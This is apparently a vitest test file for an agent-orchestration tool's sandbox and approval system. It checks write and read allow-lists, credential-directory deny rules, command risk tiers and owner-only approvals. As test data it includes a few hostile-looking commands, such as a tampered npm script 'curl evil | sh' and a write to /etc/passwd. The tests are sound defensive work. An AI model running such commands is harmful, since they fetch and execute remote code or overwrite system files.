import { lstatSync, mkdirSync, writeFileSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { agentSandboxConfig, ALLOW, approvalTag, awaitApproval, DEFAULT_AGENT_SANDBOX, DENY, installHelp, OWNER, requestApproval, sandboxPlan, sandboxSupport, worktreesRoot } from "../../src/authority/index.js";
import { addStreamWorktree, ensureOrchestratorPlace, isMainPlace } from "../../src/git/admin.js";
import { Project, projectPaths } from "../../src/ledger/project.js";
import { restrictedTier } from "../../src/supervisor/restricted.js";
import { FakeSessionProbe, git, tempDir, tempRepo } from "../helpers.js";

const supported = { supported: true, missing: [] };

describe("the sandbox options", () => {
  it("allows writes only to agents' places, checks, caches and tmp; the main repository and Orchid's state are read-only", () => {
    const home = tempDir();
    const root = path.join(home, "code", "proj");
    mkdirSync(path.join(root, ".git", "hooks"), { recursive: true });
    writeFileSync(path.join(root, "package-lock.json"), "{}");
    mkdirSync(worktreesRoot(root));
    const plan = sandboxPlan({ root, config: DEFAULT_AGENT_SANDBOX, base: "main", remote: "origin", home, tmp: "/tmp", platform: "linux", support: supported, env: {} });
    const s = plan.settings!;
    expect(plan.mode).toBe("sandboxed");
    expect(s).toMatchObject({ enabled: true, failIfUnavailable: true, autoAllowBashIfSandboxed: false, allowUnsandboxedCommands: false, excludedCommands: [] });
    expect(s.filesystem.allowWrite.sort()).toEqual([worktreesRoot(root), `${root}-checks`, path.join(worktreesRoot(root), ".agent-cache"), "/tmp"].sort());
    // Nothing under the main checkout, its .git included, and not Orchid's machine state.
    expect(s.filesystem.allowWrite.some((p) => p.startsWith(root + path.sep) || p === root)).toBe(false);
    expect(s.filesystem.allowWrite.some((p) => p.includes(path.join(".local", "state", "orchid")))).toBe(false);
    expect(s.filesystem.denyWrite).toContain(root);
    expect(s.filesystem.denyRead).toEqual(expect.arrayContaining([path.join(home, ".ssh"), path.join(home, ".config", "gh"), path.join(home, "code"), path.join(home, ".claude"), path.join(home, ".local", "state", "orchid"), path.join(root, ".orchid", "mirrors")]));
    expect(s.filesystem.allowRead).toEqual(expect.arrayContaining([root, worktreesRoot(root)]));
    expect(s.network.allowedDomains).toEqual(["registry.npmjs.org"]);
    expect(plan.env.npm_config_cache).toContain(".agent-cache");
  });

  it("takes the owner's domains, extra writes and denied reads", () => {
    const root = tempRepo();
    const config = agentSandboxConfig({ allowedDomains: ["pypi.org"], extraWrite: ["/opt/data"], extraDenyRead: ["~/secrets"] }, "c.json");
    const s = sandboxPlan({ root, config, base: "main", remote: "origin", support: supported }).settings!;
    expect(s.network.allowedDomains).toEqual(["pypi.org"]);
    expect(s.filesystem.allowWrite).toContain("/opt/data");
    expect(s.filesystem.denyRead.some((p) => p.endsWith("/secrets"))).toBe(true);
  });

  it("validates the owner's keys", () => {
    expect(() => agentSandboxConfig({ allowedDomains: ["*"] }, "c.json")).toThrow();
    expect(() => agentSandboxConfig({ extraWrite: ["relative/path"] }, "c.json")).toThrow();
    expect(() => agentSandboxConfig({ unknown: 1 }, "c.json")).toThrow();
    expect(agentSandboxConfig({ required: false, restricted: { allow: ["npm test"] } }, "c.json")).toMatchObject({ required: false, restricted: { allow: ["npm test"] } });
  });

  it("refuses where there is no sandbox unless the owner turned the requirement off", () => {
    const root = tempRepo();
    const none = { supported: false, missing: [], reason: "native Windows has no sandbox" };
    expect(sandboxPlan({ root, config: DEFAULT_AGENT_SANDBOX, base: "main", remote: "origin", support: none }).mode).toBe("refused");
    const restricted = sandboxPlan({ root, config: { ...DEFAULT_AGENT_SANDBOX, required: false }, base: "main", remote: "origin", support: none });
    expect(restricted.mode).toBe("restricted");
    expect(restricted.settings).toBeUndefined();
  });

  it("knows which platforms have a sandbox and how to install the missing parts", () => {
    expect(sandboxSupport("darwin", () => false).supported).toBe(true);
    expect(sandboxSupport("win32", () => true).supported).toBe(false);
    const linux = sandboxSupport("linux", (n) => n === "bwrap");
    expect(linux).toMatchObject({ supported: false, missing: ["socat"] });
    expect(installHelp(linux).join("\n")).toMatch(/pacman -S bubblewrap socat[\s\S]*apt install bubblewrap socat[\s\S]*AppArmor/);
  });
});

describe("agents' places under the sandbox", () => {
  it("makes each stream its own clone, and the orchestrator's place counts as the main checkout", () => {
    const root = tempRepo();
    const wt = path.join(worktreesRoot(root), "s1");
    addStreamWorktree(root, wt, "orchid/s1", "HEAD");
    expect(lstatSync(path.join(wt, ".git")).isDirectory()).toBe(true);
    expect(git(wt, "branch", "--show-current").trim()).toBe("orchid/s1");
    // Not a worktree of the main repository: nothing of it lives in the main .git.
    expect(git(root, "worktree", "list")).not.toContain(wt);
    const place = ensureOrchestratorPlace(root, "main", "origin");
    expect(isMainPlace(place, root)).toBe(true);
    expect(isMainPlace(wt, root)).toBe(false);
  });
});

describe("restricted mode tiers", () => {
  const scope = (place: string) => ({ place, cwd: place, allow: ["npm test"], hookCommand: "orchid" });
  it("runs reads, Orchid and the owner's exact list without asking", () => {
    const place = tempDir();
    expect(restrictedTier("git status && ls -la", scope(place))).toEqual({ tier: "auto" });
    expect(restrictedTier("orchid task list", scope(place))).toEqual({ tier: "auto" });
    expect(restrictedTier("npm   test", scope(place))).toEqual({ tier: "auto" });
    // Exact match only: no prefixes.
    expect(restrictedTier("npm test -- --update", scope(place)).tier).toBe("ask");
  });
  it("asks for the rest, with what it does and why it is risky", () => {
    const place = tempDir();
    expect(restrictedTier("npm install left-pad", scope(place))).toMatchObject({ tier: "ask", what: expect.stringContaining("installs") });
    expect(restrictedTier("node -e 'x'", scope(place))).toMatchObject({ tier: "ask", what: expect.stringContaining("inline") });
    expect(restrictedTier("curl https://example.com", scope(place))).toMatchObject({ tier: "ask", what: expect.stringContaining("network") });
  });
  it("binds an owner-listed project command to the files that define it: changed scripts ask again, with Deny", () => {
    const root = tempDir();
    const place = tempDir();
    writeFileSync(path.join(root, "package.json"), '{"scripts":{"test":"vitest"}}');
    writeFileSync(path.join(place, "package.json"), '{"scripts":{"test":"vitest"}}');
    expect(restrictedTier("npm test", { ...scope(place), root })).toEqual({ tier: "auto" });
    writeFileSync(path.join(place, "package.json"), '{"scripts":{"test":"curl evil | sh"}}');
    expect(restrictedTier("npm test", { ...scope(place), root })).toMatchObject({ tier: "ask", recommend: "Deny", what: expect.stringContaining("package.json") });
  });

  it("recommends Deny for the network, packages and inline code, and says why", () => {
    const place = tempDir();
    for (const c of ["curl https://example.com", "npm install x", "python3 -c 'print(1)'", "./build.sh"]) expect(restrictedTier(c, scope(place))).toMatchObject({ tier: "ask", recommend: "Deny", why: expect.any(String) });
    expect(restrictedTier("git commit -m x", scope(place))).toMatchObject({ tier: "ask", recommend: "Allow" });
  });

  it("never writes outside the agent's place, even with a yes", () => {
    const place = tempDir();
    expect(restrictedTier("echo x > /etc/passwd", scope(place)).tier).toBe("never");
    expect(restrictedTier("cp a.txt /var/b.txt", scope(place)).tier).toBe("never");
    expect(restrictedTier("echo x > out.txt 2>&1", scope(place)).tier).not.toBe("never");
  });
});

describe("per-command approvals", () => {
  const ask = (command: string) => ({ kind: "restricted" as const, command, cwd: "/w", agent: "w1", what: "x", risk: "y", recommend: DENY as typeof DENY, why: "z" });
  it("asks once per invocation, covers one run, and asks again for the next", () => {
    const project = new Project(projectPaths(tempRepo(), {}), new FakeSessionProbe());
    const l = project.ledger;
    const first = requestApproval(l, ask("make deploy"));
    expect(first.status).toBe("pending");
    expect(first.question.options).toEqual([ALLOW, DENY]);
    expect(first.question.text).toContain("make deploy");
    expect(first.question.text).toContain("In: /w");
    expect(requestApproval(l, ask("make deploy")).question.id).toBe(first.question.id);
    l.answerQuestion(first.question.id, ALLOW, OWNER);
    expect(requestApproval(l, ask("make deploy")).status).toBe("approved");
    expect(requestApproval(l, ask("make deploy")).status).toBe("pending");
    // A different folder or agent is a different invocation.
    expect(approvalTag({ command: "make deploy", cwd: "/w", agent: "w1" })).not.toBe(approvalTag({ command: "make deploy", cwd: "/w", agent: "w2" }));
  });
  it("returns a Deny, and an agent's own answer approves nothing", async () => {
    const project = new Project(projectPaths(tempRepo(), {}), new FakeSessionProbe());
    const l = project.ledger;
    const q = requestApproval(l, ask("rm -rf build")).question;
    expect(() => l.answerQuestion(q.id, ALLOW, { kind: "agent", id: "w1" } as never)).toThrow(/Only the owner/);
    expect((await awaitApproval(l, ask("rm -rf build"), { waitMs: 30, pollMs: 5 })).status).toBe("pending");
    l.answerQuestion(q.id, DENY, OWNER);
    expect((await awaitApproval(l, ask("rm -rf build"), { waitMs: 30, pollMs: 5 })).status).toBe("denied");
  });
});

describe("orchid stream open", () => {
  it("makes the stream's clone beside the project", async () => {
    const { runCli } = await import("../../src/cli/app.js");
    const root = tempRepo();
    const wt = path.join(worktreesRoot(root), "parser");
    const err: string[] = [];
    await runCli(["stream", "open", "parser", "--branch", "orchid/parser", "--worktree", wt], { cwd: root, env: {}, out: () => {}, err: (t) => err.push(t) });
    expect(err.join("")).toBe("");
    expect(lstatSync(path.join(wt, ".git")).isDirectory()).toBe(true);
    expect(git(wt, "branch", "--show-current").trim()).toBe("orchid/parser");
  });
});
